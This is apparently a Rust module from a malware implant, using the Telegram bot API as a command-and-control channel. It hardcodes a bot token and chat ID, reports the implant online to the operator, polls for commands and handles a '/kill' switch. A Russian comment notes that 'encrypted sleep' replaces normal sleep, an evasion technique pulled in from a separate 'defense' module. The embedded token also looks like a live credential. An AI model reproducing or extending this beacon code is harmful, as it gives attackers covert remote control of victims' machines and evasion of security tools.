
use reqwest::blocking::Client;
use serde_json::Value;
use std::time::Duration;
use crate::defense::secure_sleep;

pub const BOT_TOKEN: &str = "8630096865:AAGT7xPRKeUdhRPwWi8jJvEIxogGz7EA9l4";
pub const CHAT_ID: &str = "7654603406";

pub fn send_message(text: &str) {
    let client = Client::new();
    let url = format!("https://api.telegram.org/bot{}/sendMessage", BOT_TOKEN);
    let _ = client.post(&url).form(&[("chat_id", CHAT_ID), ("text", text)]).send();
}

pub fn poll_bot() {
    let client = Client::builder().timeout(Duration::from_secs(15)).build().unwrap();
    let url = format!("https://api.telegram.org/bot{}/getUpdates", BOT_TOKEN);
    let mut last_update = 0;

    send_message("vanbien: online");

    loop {
        if let Ok(resp) = client.get(&url).query(&[("offset", last_update.to_string())]).send() {
            if let Ok(json) = resp.json::<Value>() {
                if let Some(result) = json["result"].as_array() {
                    for update in result {
                        let update_id = update["update_id"].as_i64().unwrap_or(0);
                        if update_id > last_update { last_update = update_id + 1; }

                        if let Some(text) = update["message"]["text"].as_str() {
                            if text == "/kill" {
                                std::process::exit(0);
                            }
                        }
                    }
                }
            }
        }
        
        // Вместо обычного sleep используем зашифрованный сон
        unsafe { secure_sleep(3); }
    }
}
